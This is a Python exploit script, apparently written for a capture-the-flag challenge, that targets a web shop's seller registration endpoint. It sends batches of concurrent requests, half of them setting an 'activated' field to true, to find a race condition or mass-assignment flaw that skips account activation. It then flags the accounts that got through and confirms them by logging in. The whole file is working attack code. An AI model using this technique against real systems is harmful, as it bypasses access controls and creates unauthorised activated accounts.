import requests, json, threading, random, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_name():
    return "r4_" + ''.join(random.choices(string.ascii_lowercase, k=10))

results = []
lock = threading.Lock()

def send(activated_val):
    uname = rand_name()
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": activated_val})
    try:
        r = requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=15)
        with lock:
            results.append((uname, activated_val, r.status_code, r.text[:60]))
    except Exception as e:
        with lock:
            results.append((uname, activated_val, "EXC", str(e)[:60]))

N_ROUNDS = 10
BATCH = 40  # 20 true + 20 false per round, max concurrency

for round_i in range(N_ROUNDS):
    threads = []
    for _ in range(BATCH // 2):
        threads.append(threading.Thread(target=send, args=(True,)))
        threads.append(threading.Thread(target=send, args=(False,)))
    random.shuffle(threads)
    for t in threads: t.start()
    for t in threads: t.join()
    print(f"round {round_i} done, total results: {len(results)}")

print("=== checking for TRUE attempts that were NOT rejected ===")
anomalies = [r for r in results if r[1] is True and "cannot set" not in r[3].lower()]
print(f"total true attempts: {sum(1 for r in results if r[1] is True)}, anomalies: {len(anomalies)}")
for a in anomalies:
    print(a)

print("=== also verifying via login for anomaly usernames ===")
for uname, av, code, text in anomalies:
    r = requests.post(f"{BASE}/login/seller", json={"username": uname, "password": "p"}, timeout=15)
    print(uname, "->", r.text[:100])

print("done")
